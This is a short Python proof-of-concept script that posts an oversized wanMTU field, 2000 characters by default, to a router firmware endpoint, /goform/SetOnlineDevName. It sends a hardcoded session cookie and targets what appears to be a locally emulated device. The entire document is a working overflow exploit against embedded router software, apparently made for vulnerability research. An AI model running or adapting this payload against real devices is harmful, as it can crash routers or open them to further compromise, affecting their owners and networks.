import requests, sys
n = int(sys.argv[1]) if len(sys.argv) > 1 else 2000
path = sys.argv[2] if len(sys.argv) > 2 else '/goform/SetOnlineDevName'
data = {'SET': 'erger', 'wanMTU': 'w'*n, 'wans.flag': '1'}
h = {'Cookie': 'password=452b97084f53fd461f33687a27a21f4dpxatgb',
     'Referer': 'http://192.168.0.1/wan.asp', 'User-Agent': 'Mozilla/5.0'}
try:
    r = requests.post('http://127.0.0.1:8080'+path, data=data, headers=h, timeout=8)
    print(path, 'len', n, 'status', r.status_code, 'body', r.text[:200])
except Exception as e:
    print(path, 'len', n, type(e).__name__, e)
